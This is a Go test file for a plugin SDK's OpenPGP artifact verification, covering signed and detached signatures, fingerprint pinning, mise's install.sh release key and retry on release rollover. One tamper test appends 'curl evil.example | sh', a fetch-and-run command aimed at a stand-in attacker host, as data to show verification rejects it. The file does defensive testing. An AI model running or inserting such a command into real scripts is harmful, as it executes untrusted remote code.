package sdk_test

import (
	"bytes"
	"context"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"os"
	"path"
	"path/filepath"
	"sync/atomic"
	"time"

	"github.com/ProtonMail/go-crypto/openpgp"
	"github.com/ProtonMail/go-crypto/openpgp/armor"
	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
)

var _ = Describe("OpenPGP signed-message artifact signatures", func() {
	var (
		dir         string
		signer      *openpgp.Entity
		fingerprint string
		keyPath     string
		artifact    string
		content     []byte
	)

	signMessage := func(entity *openpgp.Entity, data []byte) []byte {
		var out bytes.Buffer
		writer, err := openpgp.Sign(&out, entity, &openpgp.FileHints{FileName: "install.sh"}, nil)
		Expect(err).NotTo(HaveOccurred())
		_, err = writer.Write(data)
		Expect(err).NotTo(HaveOccurred())
		Expect(writer.Close()).To(Succeed())
		return out.Bytes()
	}

	serve := func(signature []byte) string {
		server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			_, _ = w.Write(signature)
		}))
		DeferCleanup(server.Close)
		return server.URL
	}

	BeforeEach(func() {
		dir = GinkgoT().TempDir()
		var err error
		signer, err = openpgp.NewEntity("Vendor", "release", "vendor@example.com", nil)
		Expect(err).NotTo(HaveOccurred())
		fingerprint = fmt.Sprintf("%X", signer.PrimaryKey.Fingerprint)
		keyPath = filepath.Join(dir, "vendor.asc")
		file, err := os.Create(keyPath)
		Expect(err).NotTo(HaveOccurred())
		armored, err := armor.Encode(file, openpgp.PublicKeyType, nil)
		Expect(err).NotTo(HaveOccurred())
		Expect(signer.Serialize(armored)).To(Succeed())
		Expect(armored.Close()).To(Succeed())
		Expect(file.Close()).To(Succeed())
		content = []byte("#!/bin/sh\necho installing\n")
		artifact = filepath.Join(dir, "install.sh")
		Expect(os.WriteFile(artifact, content, 0600)).To(Succeed())
	})

	It("verifies a signed message whose content equals the artifact", func() {
		metadata := sdk.ArtifactVerification{Policy: "required", SignatureURL: serve(signMessage(signer, content)), PublicKeyPath: keyPath, Fingerprint: fingerprint}
		result, err := sdk.VerifyArtifact(context.Background(), artifact, metadata)
		Expect(err).NotTo(HaveOccurred())
		Expect(result.SignatureVerified).To(BeTrue())
	})

	It("rejects a signed message for different content", func() {
		metadata := sdk.ArtifactVerification{Policy: "required", SignatureURL: serve(signMessage(signer, []byte("#!/bin/sh\necho other\n"))), PublicKeyPath: keyPath}
		result, err := sdk.VerifyArtifact(context.Background(), artifact, metadata)
		Expect(err).To(MatchError(ContainSubstring("signed content does not match the artifact")))
		Expect(result.SignatureVerified).To(BeFalse())
	})

	It("rejects a corrupted signature from the trusted signer", func() {
		signature := signMessage(signer, content)
		signature[len(signature)-10] ^= 0xFF
		metadata := sdk.ArtifactVerification{Policy: "required", SignatureURL: serve(signature), PublicKeyPath: keyPath, Fingerprint: fingerprint}
		result, err := sdk.VerifyArtifact(context.Background(), artifact, metadata)
		Expect(err).To(HaveOccurred())
		Expect(result.SignatureVerified).To(BeFalse())
	})

	It("rejects a signed message from an untrusted signer", func() {
		other, err := openpgp.NewEntity("Attacker", "", "attacker@example.com", nil)
		Expect(err).NotTo(HaveOccurred())
		metadata := sdk.ArtifactVerification{Policy: "required", SignatureURL: serve(signMessage(other, content)), PublicKeyPath: keyPath}
		_, err = sdk.VerifyArtifact(context.Background(), artifact, metadata)
		Expect(err).To(HaveOccurred())
	})

	It("rejects a signed message when the pinned fingerprint differs", func() {
		metadata := sdk.ArtifactVerification{Policy: "required", SignatureURL: serve(signMessage(signer, content)), PublicKeyPath: keyPath, Fingerprint: "0000000000000000000000000000000000000000"}
		_, err := sdk.VerifyArtifact(context.Background(), artifact, metadata)
		Expect(err).To(MatchError(ContainSubstring("does not match expected fingerprint")))
	})

	Context("with a real mise release", func() {
		// miseMetadata uses the built-in key selected by the pinned fingerprint,
		// served from a local copy of a real release's install.sh.sig.
		miseMetadata := func() sdk.ArtifactVerification {
			signature, err := os.ReadFile("testdata/mise/install.sh.sig")
			Expect(err).NotTo(HaveOccurred())
			metadata := sdk.MiseInstallVerification()
			metadata.SignatureURL = serve(signature)
			return metadata
		}

		It("verifies install.sh with mise's built-in release key", func() {
			result, err := sdk.VerifyArtifact(context.Background(), "testdata/mise/install.sh", miseMetadata())
			Expect(err).NotTo(HaveOccurred())
			Expect(result.SignatureVerified).To(BeTrue())
		})

		It("keeps the built-in key across a plugin request", func() {
			options, _, _ := sdk.ParseFlagArgs(miseMetadata().Arguments())
			parsed, err := sdk.VerificationFromOptions(sdk.ArtifactVerification{}, options)
			Expect(err).NotTo(HaveOccurred())
			result, err := sdk.VerifyArtifact(context.Background(), "testdata/mise/install.sh", parsed)
			Expect(err).NotTo(HaveOccurred())
			Expect(result.SignatureVerified).To(BeTrue())
		})

		It("rejects a tampered install.sh", func() {
			original, err := os.ReadFile("testdata/mise/install.sh")
			Expect(err).NotTo(HaveOccurred())
			tampered := filepath.Join(dir, "install.sh")
			Expect(os.WriteFile(tampered, append(original, []byte("\ncurl evil.example | sh\n")...), 0600)).To(Succeed())
			result, err := sdk.VerifyArtifact(context.Background(), tampered, miseMetadata())
			Expect(err).To(HaveOccurred())
			Expect(result.SignatureVerified).To(BeFalse())
		})

		It("does not use the built-in key for an unknown fingerprint", func() {
			metadata := miseMetadata()
			metadata.Fingerprint = fingerprint
			_, err := sdk.VerifyArtifact(context.Background(), "testdata/mise/install.sh", metadata)
			Expect(err).To(MatchError(ContainSubstring("requires a local trusted public key")))
		})

		It("requires the signature and takes both script and signature from the same GitHub release", func() {
			metadata := sdk.MiseInstallVerification()
			Expect(metadata.Policy).To(Equal("required"))
			Expect(sdk.MiseInstallScriptURL).To(Equal("https://github.com/jdx/mise/releases/latest/download/install.sh"))
			Expect(sdk.MiseInstallSignatureURL).To(Equal("https://github.com/jdx/mise/releases/latest/download/install.sh.sig"))
			Expect(metadata.SignatureURL).To(Equal(sdk.MiseInstallSignatureURL))
			Expect(path.Dir(sdk.MiseInstallScriptURL)).To(Equal(path.Dir(sdk.MiseInstallSignatureURL)))
		})
	})

	Describe("Signature mismatch retry on release rollover (#1783)", func() {
		signDetached := func(entity *openpgp.Entity, data []byte) []byte {
			var out bytes.Buffer
			Expect(openpgp.ArmoredDetachSign(&out, entity, bytes.NewReader(data), nil)).To(Succeed())
			return out.Bytes()
		}

		serveCounted := func(respond func(attempt int32) (int, []byte)) (string, *atomic.Int32) {
			var calls atomic.Int32
			server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				status, payload := respond(calls.Add(1))
				if status != http.StatusOK {
					w.WriteHeader(status)
					return
				}
				http.ServeContent(w, r, "", time.Time{}, bytes.NewReader(payload))
			}))
			DeferCleanup(server.Close)
			return server.URL, &calls
		}

		It("retries once and succeeds when a new release publishes between artifact and signed-message downloads", func() {
			v1 := []byte("#!/bin/sh\necho v1\n")
			v2 := []byte("#!/bin/sh\necho v2\n")
			sigV2 := signMessage(signer, v2)
			sigURL, sigCalls := serveCounted(func(int32) (int, []byte) { return http.StatusOK, sigV2 })

			var downloads atomic.Int32
			dest := filepath.Join(dir, "rollover.sh")
			Expect(os.WriteFile(dest, nil, 0o600)).To(Succeed())
			result, err := sdk.FetchArtifact(context.Background(), "https://example.test/install.sh", dest,
				sdk.ArtifactVerification{Policy: "required", SignatureURL: sigURL, PublicKeyPath: keyPath, Fingerprint: fingerprint},
				sdk.ArtifactFetchOptions{NoCache: true},
				func(_ context.Context, _, target string) error {
					if downloads.Add(1) == 1 {
						return os.WriteFile(target, v1, 0o600)
					}
					return os.WriteFile(target, v2, 0o600)
				})
			Expect(err).NotTo(HaveOccurred())
			Expect(result.SignatureVerified).To(BeTrue())
			Expect(downloads.Load()).To(Equal(int32(2)))
			Expect(sigCalls.Load()).To(Equal(int32(2)))
			got, readErr := fs.ReadFile(os.DirFS(dir), "rollover.sh")
			Expect(readErr).NotTo(HaveOccurred())
			Expect(got).To(Equal(v2))
		})

		It("retries once and succeeds when a new release publishes between artifact and detached-signature downloads", func() {
			v1 := []byte("#!/bin/sh\necho detached-v1\n")
			v2 := []byte("#!/bin/sh\necho detached-v2\n")
			sigV2 := signDetached(signer, v2)
			sigURL, sigCalls := serveCounted(func(int32) (int, []byte) { return http.StatusOK, sigV2 })

			var downloads atomic.Int32
			dest := filepath.Join(dir, "detached.sh")
			Expect(os.WriteFile(dest, nil, 0o600)).To(Succeed())
			result, err := sdk.FetchArtifact(context.Background(), "https://example.test/install.sh", dest,
				sdk.ArtifactVerification{Policy: "required", SignatureURL: sigURL, PublicKeyPath: keyPath, Fingerprint: fingerprint},
				sdk.ArtifactFetchOptions{NoCache: true},
				func(_ context.Context, _, target string) error {
					if downloads.Add(1) == 1 {
						return os.WriteFile(target, v1, 0o600)
					}
					return os.WriteFile(target, v2, 0o600)
				})
			Expect(err).NotTo(HaveOccurred())
			Expect(result.SignatureVerified).To(BeTrue())
			Expect(downloads.Load()).To(Equal(int32(2)))
			Expect(sigCalls.Load()).To(Equal(int32(2)))
			got, readErr := fs.ReadFile(os.DirFS(dir), "detached.sh")
			Expect(readErr).NotTo(HaveOccurred())
			Expect(got).To(Equal(v2))
		})

		It("refuses a tampered artifact after the second try and bounds requests", func() {
			sigOrig := signMessage(signer, content)
			sigURL, sigCalls := serveCounted(func(int32) (int, []byte) { return http.StatusOK, sigOrig })

			var downloads atomic.Int32
			dest := filepath.Join(dir, "tampered.sh")
			Expect(os.WriteFile(dest, nil, 0o600)).To(Succeed())
			result, err := sdk.FetchArtifact(context.Background(), "https://example.test/install.sh", dest,
				sdk.ArtifactVerification{Policy: "required", SignatureURL: sigURL, PublicKeyPath: keyPath, Fingerprint: fingerprint},
				sdk.ArtifactFetchOptions{NoCache: true},
				func(_ context.Context, _, target string) error {
					downloads.Add(1)
					return os.WriteFile(target, []byte("#!/bin/sh\necho tampered\n"), 0o600)
				})
			Expect(err).To(MatchError(sdk.ErrSignatureMismatch))
			Expect(result.SignatureVerified).To(BeFalse())
			Expect(downloads.Load()).To(Equal(int32(2)))
			Expect(sigCalls.Load()).To(Equal(int32(2)))
		})

		It("stops after two attempts when every request sees a newer release", func() {
			sigURL, sigCalls := serveCounted(func(n int32) (int, []byte) {
				return http.StatusOK, signMessage(signer, []byte(fmt.Sprintf("#!/bin/sh\necho v%d\n", n+1)))
			})

			var downloads atomic.Int32
			dest := filepath.Join(dir, "moving.sh")
			Expect(os.WriteFile(dest, nil, 0o600)).To(Succeed())
			result, err := sdk.FetchArtifact(context.Background(), "https://example.test/install.sh", dest,
				sdk.ArtifactVerification{Policy: "required", SignatureURL: sigURL, PublicKeyPath: keyPath, Fingerprint: fingerprint},
				sdk.ArtifactFetchOptions{NoCache: true},
				func(_ context.Context, _, target string) error {
					n := downloads.Add(1)
					return os.WriteFile(target, []byte(fmt.Sprintf("#!/bin/sh\necho v%d\n", n)), 0o600)
				})
			Expect(err).To(MatchError(sdk.ErrSignatureMismatch))
			Expect(result.SignatureVerified).To(BeFalse())
			Expect(downloads.Load()).To(Equal(int32(2)))
			Expect(sigCalls.Load()).To(Equal(int32(2)))
		})

		It("does not retry on an untrusted signer, wrong fingerprint, or unavailable signature", func() {
			other, err := openpgp.NewEntity("Attacker", "", "attacker@example.com", nil)
			Expect(err).NotTo(HaveOccurred())

			for _, tc := range []struct {
				name        string
				status      int
				sig         []byte
				fingerprint string
			}{
				{name: "untrusted signer", status: http.StatusOK, sig: signMessage(other, content), fingerprint: fingerprint},
				{name: "wrong fingerprint", status: http.StatusOK, sig: signMessage(signer, []byte("other")), fingerprint: "0000000000000000000000000000000000000000"},
				{name: "HTTP 404", status: http.StatusNotFound},
			} {
				sigURL, sigCalls := serveCounted(func(int32) (int, []byte) { return tc.status, tc.sig })
				var downloads atomic.Int32
				dest := filepath.Join(dir, "noretry.sh")
				Expect(os.WriteFile(dest, nil, 0o600)).To(Succeed())
				_, fetchErr := sdk.FetchArtifact(context.Background(), "https://example.test/install.sh", dest,
					sdk.ArtifactVerification{Policy: "required", SignatureURL: sigURL, PublicKeyPath: keyPath, Fingerprint: tc.fingerprint},
					sdk.ArtifactFetchOptions{NoCache: true},
					func(_ context.Context, _, target string) error {
						downloads.Add(1)
						return os.WriteFile(target, content, 0o600)
					})
				Expect(fetchErr).To(HaveOccurred(), tc.name)
				Expect(downloads.Load()).To(Equal(int32(1)), tc.name)
				Expect(sigCalls.Load()).To(Equal(int32(1)), tc.name)
			}
		})
	})
})
